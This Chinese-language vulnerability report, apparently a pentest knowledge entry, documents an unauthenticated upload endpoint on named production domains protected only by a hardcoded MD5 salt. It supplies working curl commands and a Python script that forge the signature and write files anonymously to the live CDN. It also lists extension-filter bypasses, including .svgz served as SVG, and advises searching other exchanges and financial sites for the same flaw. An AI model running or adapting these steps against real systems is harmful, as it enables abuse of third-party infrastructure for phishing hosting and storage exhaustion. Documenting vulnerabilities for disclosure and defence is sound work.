# 图片上传服务零鉴权（硬编码 MD5 盐）→ 匿名写入生产图片 CDN

> 入口：`https://img2.btuserlog.com/api/upload`、`https://img2.btuserlog.com/api/uploadFile`
> 同盐同算法的前端入口：`https://www.btcc.com/api/upload`（Next.js，同样零鉴权）
> 签名：`sign = md5("BCAPI20220816" + unix_ts_seconds)`
> 落地：`https://img2.btuserlog.com/btcc/[<serverName>/]<yyyymmdd>/<name>.<ext>`（ACAO:*，匿名可读）

## 一、前置条件

1. 无需账号 / Cookie / Authorization / token / 设备指纹。
2. 盐 `BCAPI20220816` 来自公开前端 JS 与官方 APK dex（`ApiServiceUpload`、`_app-*.js`），
   属于硬编码常量，不是有效鉴权。
3. 直连 `img2.btuserlog.com` 时只有 `/api/*` 前缀能到应用层；其他路径返回 Cloudflare/nginx
   挑战页（403）。
4. 执行机有系统代理时：`curl --noproxy '*'`、`requests` 的 `s.trust_env = False`，
   否则代理会改写 multipart 造成假成功/假失败。
5. 串行间隔 ≥4s，避免触发风控。

## 二、基线判定（先确认路由与应用层可达）

```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
     https://img2.btuserlog.com/api/upload
# → 405 {"status":405,"error":"Method Not Allowed","message":"Request method 'GET' not supported",
#        "path":"/api/upload"}   = Spring 路由存在
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
     https://img2.btuserlog.com/zzq_nonexistent
# → 403 Cloudflare/nginx 挑战页            = 只有 /api/* 前缀可达应用层
curl -sS --noproxy '*' -X POST https://img2.btuserlog.com/api/upload \
     -F 'dummy=1'
# → {"code":500,"message":"签名错误","data":null}   = 签名是唯一门槛
```

## 三、签名与最小复现

```bash
TS=$(date +%s)                                   # 必须秒，不是毫秒
SIGN=$(printf '%s' "BCAPI20220816${TS}" | md5sum | cut -d' ' -f1)   # 32 位小写
base64 -d > /tmp/a.png <<'B64'
iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==
B64

# /api/upload（file + ts + sign）
curl -sS --noproxy '*' 'https://img2.btuserlog.com/api/upload' \
  -H 'lang: en-US' \
  -F 'file=@/tmp/a.png;filename=a.png;type=image/png' \
  -F "ts=${TS}" -F "sign=${SIGN}"
# → {"code":200,"message":"操作成功","data":[{"result":"https://img2.btuserlog.com/btcc/mis/20261118/<uuid>.png","success":true}]}
```

```bash
# /api/uploadFile（多一个 serverName 控制 CDN 目录段）
TS=$(date +%s); SIGN=$(printf '%s' "BCAPI20220816${TS}" | md5sum | cut -d' ' -f1)
curl -sS --noproxy '*' 'https://img2.btuserlog.com/api/uploadFile' \
  -F 'file=@/tmp/a.png;filename=a.png;type=image/png' \
  -F 'serverName=zzqnonexist' -F "ts=${TS}" -F "sign=${SIGN}"
# → data[0].result = https://img2.btuserlog.com/btcc/zzqnonexist/20261118/<uuid>.png
# serverName=zzq3446/sub → /btcc/zzq3446/sub/...（多级子目录可落地）
# serverName=..          → {"result":"非法文件路径","success":false}（未突破 /btcc/ 前缀）
```

Python 版（两个端点通用）：

```python
#!/usr/bin/env python3
import base64, hashlib, time, sys, requests

HOST = sys.argv[1] if len(sys.argv) > 1 else "https://img2.btuserlog.com"
SALT = "BCAPI20220816"
PNG1x1 = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==")

def sign(ts: str) -> str:
    return hashlib.md5((SALT + ts).encode()).hexdigest()

def up(path="/api/upload", filename="a.png", data=b"", server=None):
    s = requests.Session(); s.trust_env = False          # 关键：不要走系统代理
    ts = str(int(time.time()))                            # 秒
    form = {"ts": ts, "sign": sign(ts)}
    if server:
        form["serverName"] = server
    r = s.post(HOST.rstrip("/") + path,
               files={"file": (filename, data or PNG1x1, "image/png")},
               data=form, headers={"lang": "en-US"}, timeout=20)
    print(r.status_code, r.text[:400])
    return r

if __name__ == "__main__":
    r = up()
    try:
        url = r.json()["data"][0]["result"]
    except Exception:
        sys.exit("未拿到 result，看上面的回显")
    b = requests.get(url, timeout=20)                     # 零凭据回读
    print(b.status_code, b.headers.get("content-type"),
          b.headers.get("access-control-allow-origin"), len(b.content))
```

## 四、目录 / 文件名 / 扩展名边界（/api/uploadFile 实测矩阵）

| 提交 | 结果 |
|---|---|
| `serverName=zzqnonexist` | 落在 `/btcc/zzqnonexist/<yyyymmdd>/`（可自造命名空间） |
| `serverName=zzq3446/sub` | 多级子目录可落地并回读 200 |
| `serverName=..` | `非法文件路径`，未突破 `/btcc/` 前缀 |
| `filename=a.png` | 原名保留；重名第二次自动改名，不覆盖原对象 |
| `.php` / `.jsp` / `.html` / `.htm` / `.xhtml` / `.svg` / `a.png.html` | `文件上传失败`（扩展名黑名单） |
| HTML 内容伪装 `.png/.jpg/.txt` | `不支持该类文件！`（按魔数只收栅格图） |
| `.html.` / `.svg.` 尾点绕过 | 可落盘，但回读 `Content-Type: application/octet-stream`，不按 HTML 渲染 |
| `.svgz` + 纯文本 SVG 内容 | **成功落地**，回读 `200 / content-type: image/svg+xml / ACAO:*`，body 与上传件一致 |

`.svgz` 请求示例：

```bash
printf '<svg xmlns="http://www.w3.org/2000/svg"><rect width="8" height="8"/></svg>' > /tmp/b.svgz
TS=$(date +%s); SIGN=$(printf '%s' "BCAPI20220816${TS}" | md5sum | cut -d' ' -f1)
curl -sS --noproxy '*' 'https://img2.btuserlog.com/api/uploadFile' \
  -F 'file=@/tmp/b.svgz;filename=zzq.svgz;type=image/svg+xml' \
  -F "ts=${TS}" -F "sign=${SIGN}"
# → {"code":200,...,"result":"https://img2.btuserlog.com/btcc/mis/<date>/zzq.svgz"}
# 零凭据 GET → 200 image/svg+xml + ACAO:*
```

## 五、判据

1. 上传返回 `{"code":200,"message":"操作成功","data":[{"result":"https://img2.btuserlog.com/btcc/...","success":true}]}`；
2. 零凭据 GET 该 URL：`200` + `content-type` 为图片（或 `.svgz` 时为 `image/svg+xml`）
   + `access-control-allow-origin: *`；
3. 回读字节与上传件一致（非占位图/转存）。

签名本身的有效性对照（证伪用）：correct ts + 全 0 sign、或不带 ts/sign → `{"code":500,"message":"签名错误"}`；
带随机 `Authorization: Bearer` 不影响结果 → 只有签名校验，没有身份体系。
旧时间戳（ts ±7200）同样通过 → 签名无时间窗。

## 六、影响与边界（务必按此收口）

- **成立**：匿名者可在生产图片域名下无限量写入（存储/带宽消耗）、借用品牌域名托管任意图片
  （钓鱼素材/违法内容）、自造任意目录段与文件名；对象公网可读且 `ACAO:*`，
  可被任意站点跨域引用。
- **`.svgz` 是唯一的内容类型突破口**：SVG 以 `image/svg+xml` 内联回吐，具备存储型
  output encoding validation 的载体条件；但含 `onload=` 等脚本载荷的 SVG 会被 CF WAF 403 挑战，
  本轮未验证脚本执行 → 不要写成已确认的 XSS。
- **不成立**：`.php/.jsp/.html/.svg` 被扩展名黑名单 + 魔数校验拦死，没有 webshell / HTML 注入；
  `serverName=..` 不能穿越；目录列举返回 404 Spring JSON（对象不可枚举）。
- 定级 medium：零鉴权写生产 CDN + 可控目录/文件名 + SVG MIME 回吐；
  不含命令执行、不含站点内容伪造。

## 七、失败时的常见原因

| 现象 | 原因 |
|---|---|
| `签名错误` | ts 用了毫秒；或 salt 拼接线/大小写不对（md5 小写 32 位） |
| `不支持该类文件！` | 内容不是可识别栅格图（魔数校验）；这是预期，不代表接口不存在 |
| `文件上传失败` | 扩展名在黑名单（php/jsp/html/svg 等） |
| 403 Cloudflare 挑战页 | 走了 `/api/` 以外路径，或请求被 CDN 拦；回到 `/api/*` 前缀并降速 |
| 响应是代理页/空 body | 没加 `--noproxy '*'` / `trust_env=False` |
| 上传成功但回读 404 | CDN 短延迟，稍后重试；或换域名导致对象落在别的 `/btcc/` 前缀 |
| `非法文件路径` | serverName 含 `..` 或其他穿越字符 |

## 八、复用要点

- 该签名算法无时间窗、无身份态，`sign` 只是"防爬/防滥用"的装饰：任何从公开 JS/APK
  取到盐的匿名者都能复算。同类交易所/金融站按 `md5(`、`sign`、`ts`、`FormData`、
  `/api/upload`、硬编码盐 的指纹搜一遍即可套用。
- 判定顺序固定：①匿名上传 → ②零凭据回读（含 ACAO）→ ③目录/文件名可控性 →
  ④扩展名与内容类型边界（尤其尾点、`.svgz`）→ ⑤重放/限流。
- 历史记录：同盐同算法在 `https://www.btcc.com/api/upload`（Next.js 前端）与官方 APK
  `ApiServiceUpload.uploadPicture` 中同样存在（APK 静态取证见条目
  `btcc-android-apk-hardcoded-trulioo-kyc-and-sign-key`）。